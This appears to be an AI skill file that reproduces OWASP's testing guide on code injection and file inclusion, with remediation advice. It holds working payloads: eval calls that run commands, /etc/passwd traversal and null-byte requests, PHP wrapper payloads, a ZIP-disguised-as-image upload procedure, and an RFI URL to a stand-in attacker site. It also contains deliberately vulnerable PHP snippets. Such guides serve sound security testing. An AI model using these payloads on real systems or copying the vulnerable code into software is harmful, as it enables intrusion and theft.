---
name: code-injection
description: Testing for Code Injection (WSTG-INJT-05) during authorized web application security assessments.
---

# Code Injection

Source: OWASP Web Security Testing Guide, WSTG-INJT-05 — https://wstg.owasp.org/latest/11-Injection/05-Code_Injection/

## Summary

This section describes how a tester can check if it is possible to enter code as input on a web page and have it executed by the web server.

In [Code Injection](https://owasp.org/www-community/attacks/Code_Injection) testing, a tester submits input that is processed by the web server as dynamic code or as an included file. These tests can target any server-side language that can evaluate a string as code, such as PHP, Python, or JavaScript. Proper input validation and secure coding practices need to be employed to protect against these attacks.

## Test Objectives

- Identify injection points where you can inject code into the application.
- Assess the injection severity.

## How to Test

### Black-Box Testing

#### Evaluated Input

Look for parameters whose values look like expressions, templates, filters, or calculations, and send a value that changes when it is evaluated. If the application returns the result of the expression instead of the text that was sent, the input is being run as code. A follow-up value that calls a function confirms it, and an incomplete expression often causes a parse error.

For example, a calculator page passes the `expr` parameter to PHP's `eval()`. Sending these values to `https://www.example.com/calc.php?expr=` (URL-encoded) gives the following responses:

|Value of `expr`|Response|
|---------------|--------|
|`7*6`|`Result: 42`|
|`phpversion()`|`Result: 8.3.6`|
|`exec('id')`|`Result: uid=33(www-data) gid=33(www-data) groups=33(www-data)`|
|`7*`|`500 Internal Server Error`|

The first value shows that the input is evaluated, the second confirms that it runs as PHP, and the third shows that code injection gives operating system command execution as the web server user.

#### PHP Injection Vulnerabilities

Using the querystring, the tester can inject code (in this example, a malicious URL) to be processed as part of the included file:

`https://www.example.com/uptime.php?pin=https://www.example2.com/packx1/cs.jpg?&cmd=uname%20-a`

> The malicious URL is accepted as a parameter for the PHP page, which will later use the value in an included file.

### Gray-Box Testing

#### Code Evaluation Functions

Examine the code for user input that reaches a function that runs a string as code:

- PHP: `eval()`, and in older versions `assert()` with a string argument (removed in PHP 8.0), `create_function()` (removed in PHP 8.0), and `preg_replace()` with the `/e` modifier (removed in PHP 7.0)
- Python: `eval()` and `exec()` (and `compile()`, which only produces a code object that `exec()` or `eval()` then runs, so compilation alone is not execution)
- JavaScript and Node.js: `eval()`, `new Function()`, `setTimeout()` and `setInterval()` with a string argument, and the `vm` module
- Ruby: `eval()`, `instance_eval()`, and `class_eval()`
- Java: `ScriptEngine.eval()` and expression language evaluators

The calculator in the previous example builds its code from the request:

```php
<?php
$expr = $_GET['expr'] ?? '0';
eval('$result = ' . $expr . ';');
echo "Result: " . $result . "\n";
```

Any PHP code in `expr` runs with the privileges of the web server. Input that only needs to be calculated or filtered should be handled by a parser that accepts a fixed set of operations, never by passing it to an evaluation function.

### References

- [Insecure.org](https://insecure.org/)
- [Wikipedia](https://www.wikipedia.org)
- [OWASP Community - Code Injection](https://community.owasp.org/attacks/Code_Injection)

## Sub-topic: File Inclusion

Source: https://wstg.owasp.org/latest/11-Injection/05.1-File_Inclusion/

### Summary

The File Inclusion vulnerability allows an attacker to include a file, usually exploiting a "dynamic file inclusion" mechanism implemented in the target application. The vulnerability occurs due to the use of user-supplied input without proper validation.

This can lead to something as simple as outputting the contents of the file, but it can also lead to:

- Code execution on the web server
- Code execution on the client-side such as JavaScript which can lead to other attacks such as cross site scripting (XSS)
- Denial of Service (DoS)
- Sensitive Information Disclosure

Local File Inclusion (LFI) is the process of including files that are already present on the server through exploitation of vulnerable inclusion procedures implemented in the application. For example, this vulnerability occurs when a page receives input that is a path to a local file. This input is not properly sanitized, allowing directory traversal characters to be injected (such as `../` -- see [Directory Traversal and File Include](https://wstg.owasp.org/latest/11-Injection/09-Authorization/01-Directory_Traversal_File_Include/)).

Remote File Inclusion (RFI) is the process of including files from remote sources through exploitation of vulnerable inclusion procedures implemented in the application. For example, this vulnerability occurs when a page receives input that is the URL to a remote file. This input is not properly sanitized, allowing external URLs to be injected.

In both cases, although most examples point to vulnerable PHP scripts, keep in mind that it is also common in other technologies such as JSP and ASP.

This test and [Directory Traversal and File Include](https://wstg.owasp.org/latest/11-Injection/09-Authorization/01-Directory_Traversal_File_Include/) overlap, but have different scopes:

- Path traversal and unauthorized access to files are covered in Directory Traversal and File Include.
- Exploiting a dynamic file inclusion mechanism, which can lead to code execution, is covered here.
- LFI often involves both weaknesses, so follow both tests where they apply.

### Test Objectives

- Identify file inclusion points.
- Assess the severity or potential impact of the vulnerabilities.

### How to Test

#### Local File Inclusion

Since LFI occurs when paths passed to `include` statements are not properly sanitized, in a black-box testing approach, look for functionality that accepts file names/paths as parameters.

Consider the following example:

`https://vulnerable_host/preview.php?file=example.html`

This looks to be a promising place to try LFI. If the application does not select the appropriate page given in the `file` parameter and instead directly includes the input, it is possible to include arbitrary files from the server.

A typical proof-of-concept exploit would be to attempt to load the `passwd` file with:

`https://vulnerable_host/preview.php?file=../../../../etc/passwd`

If the above mentioned conditions are met, an attacker would see something like the following included in the response:

```bash
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
alex:x:500:500:alex:/home/alex:/bin/bash
margo:x:501:501::/home/margo:/bin/bash
...
```

Even when such a vulnerability exists, its exploitation could be more complex in real life scenarios. Consider the following piece of code:

```php
<?php include($_GET['file'].".php"); ?>
```

Simple substitution with a random filename would not work as the postfix `.php` is appended to the provided input. In order to bypass it, a tester can use several techniques to get the expected exploitation.

##### Null Byte Injection

The `null character` (also known as `null terminator` or `null byte`) is a control character with the value zero present in many character sets that is being used as a reserved character to mark the end of a string. Once used, any character after this special byte will be ignored. Commonly the way to inject this character would be with the URL encoded string `%00` by appending it to the requested path. In the previous sample, performing a request to `https://vulnerable_host/preview.php?file=../../../../etc/passwd%00` would ignore the `.php` extension being added to the input filename, returning to an attacker a list of basic users as a result of a successful exploitation.

##### Path and Dot Truncation

Most PHP installations have a filename limit of 4096 bytes. If any given filename is longer than that length, PHP simply truncates it, discarding any additional characters. Abusing this behavior makes it possible to make the PHP engine ignore the `.php` extension by moving it out of the 4096 bytes limit. When this happens, no error is triggered; the additional characters are simply dropped and PHP continues its execution normally.

This bypass would commonly be combined with other logic bypass strategies such as encoding part of the file path with Unicode encoding, the introduction of double encoding, or any other input that would still represent the valid desired filename.

##### PHP Wrappers

Local File Inclusion vulnerabilities are commonly seen as read only vulnerabilities that an attacker can use to read sensitive data from the server hosting the vulnerable application. However, in some specific implementations this vulnerability can be used to upgrade the attack [from LFI to Remote Code Execution](https://corben.io/blog/17-01-01-zip-to-rce-lfi) vulnerabilities that could potentially fully compromise the host.

This enhancement is common when an attacker could be able to combine the [LFI vulnerability with certain PHP wrappers](https://www.invicti.com/blog/web-security/php-stream-wrappers).

A wrapper is a code that surrounds other code to perform some added functionality. PHP implements many [built-in wrappers](https://www.php.net/manual/en/wrappers.php) to be used with file system functions. Once their usage is detected during the testing process of an application, it's a good practice to try to abuse it to identify the real risk of the detected weakness(es). Below is a list with the most commonly used wrappers, even though you should consider that it is not exhaustive and at the same time it is possible to register custom wrappers that if employed by the target, would require a deeper adhoc analysis.

###### PHP Filter

Used to access the local file system; this is a case insensitive wrapper that provides the capability to apply filters to a stream at the time of opening a file. This wrapper can be used to get content of a file preventing the server from executing it. For example, allowing an attacker to read the content of PHP files to get source code to identify sensitive information such as credentials or other exploitable vulnerabilities.

The wrapper can be used like `php://filter/convert.base64-encode/resource=FILE` where `FILE` is the file to retrieve. As a result of the usage of this execution, the content of the target file would be read, encoded to base64 (this is the step that prevents the execution server-side), and returned to the User-Agent.

###### PHP ZIP

In PHP 7.2.0, the `zip://` wrapper was introduced to manipulate `zip` compressed files. This wrapper expects the following parameter structure: `zip:///filename_path#internal_filename`. The `filename_path` is the path to the malicious ZIP archive and `internal_filename` is the path of the malicious file placed inside the processed ZIP file. During the exploitation, it's common that the `#` would be encoded with its URL encoded value `%23`.

Abuse of this wrapper could allow an attacker to design a malicious ZIP file that could be uploaded to the server, for example as an avatar image or using any file upload system available on the target site (the `php:zip://` wrapper does not require the ZIP file to have any specific extension) to be executed by the LFI vulnerability.

In order to test this vulnerability, the following procedure could be followed to attack the previous code example provided.

1. Create the PHP file to be executed, for example with the content `<?php phpinfo(); ?>` and save it as `code.php`.
2. Compress it as a new ZIP file called `target.zip`.
3. Rename the `target.zip` file to `target.jpg` to bypass the extension validation and upload it to the target website as your avatar image.
4. Supposing that the `target.jpg` file is stored locally on the server to the `../avatar/target.jpg` path, exploit the vulnerability with the PHP ZIP wrapper by injecting the following payload to the vulnerable URL: `zip://../avatar/target.jpg%23code` (remember that `%23` corresponds to `#`).

Since in this sample the `.php` extension is concatenated to the payload, the request to `https://vulnerable_host/preview.php?file=zip://../avatar/target.jpg%23code` will result in the execution of the `code.php` file existing in the malicious ZIP file.

###### PHP Data

Available since PHP 5.2.0, this wrapper expects the following usage: `data://text/plain;base64,BASE64_STR` where `BASE64_STR` is expected to be the base64 encoded content of the file to be processed. It's important to consider that this wrapper would only be available if the option `allow_url_include` would be enabled.

In order to test for LFI using this wrapper, the code to be executed should be base64 encoded. For example, `<?php phpinfo(); ?>` would be encoded as: `PD9waHAgcGhwaW5mbygpOyA/Pg==` and the payload would be represented as: `data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==`.

###### PHP Expect

This wrapper, which is not enabled by default, provides access to processes `stdio`, `stdout`, and `stderr`. Given in the format `expect://command`, the server would execute the provided command using `BASH` and return the result.

#### Remote File Inclusion

Since RFI occurs when URLs passed to `include` statements are not properly sanitized, in a black-box testing approach, look for scripts that take filenames as parameters. Consider the following PHP example:

```php
$incfile = $_REQUEST["file"];
include($incfile.".php");
```

In this example the path is extracted from the HTTP request and no input validation is done (for example, by checking the input against an allow list), so this snippet of code is vulnerable to this type of attack. Consider the following URL:

`https://vulnerable_host/vuln_page.php?file=https://attacker_site/malicous_page`

In this case the remote file is going to be included and any code contained in it is going to be run by the server.

If the application fetches the URL but does not include or run the response, the parameter can still be vulnerable to [Server-Side Request Forgery](https://wstg.owasp.org/latest/11-Injection/23-Server-Side_Request_Forgery/).

### Related Test Cases

- [Directory Traversal and File Include](https://wstg.owasp.org/latest/11-Injection/09-Authorization/01-Directory_Traversal_File_Include/)
- [Server-Side Request Forgery](https://wstg.owasp.org/latest/11-Injection/23-Server-Side_Request_Forgery/)

### Remediation

The most effective solution to eliminate file inclusion vulnerabilities is to avoid passing user-submitted input to any filesystem/framework API. If this is not possible, the application can maintain an allow list of files that may be included by the page, and then use an identifier (for example, the index number) to access the selected file. Any request containing an invalid identifier should be rejected so that there is no opportunity for malicious users to manipulate the path.
Check out the [File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html) for good security practices on this topic.

### Tools

- [Zed Attack Proxy (ZAP)](https://www.zaproxy.org)
- [ffuf](https://github.com/ffuf/ffuf), to fuzz inclusion parameters with traversal and wrapper wordlists
- [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator), to build `php://filter` chains that turn a local file inclusion into code execution

### References

- [Wikipedia](https://en.wikipedia.org/wiki/File_inclusion_vulnerability)
- [Null character](https://en.wikipedia.org/wiki/Null_character)
- [Unicode Encoding](https://owasp.org/www-community/attacks/Unicode_Encoding)
- [Double Encoding](https://owasp.org/www-community/Double_Encoding)
- [PHP Supported Protocols and Wrappers](https://www.php.net/manual/en/wrappers.php)
- [RFC 2397 - The "data" URL scheme](https://www.rfc-editor.org/rfc/rfc2397)
- [Wikipedia: "Remote File Inclusion"](https://en.wikipedia.org/wiki/Remote_File_Inclusion)
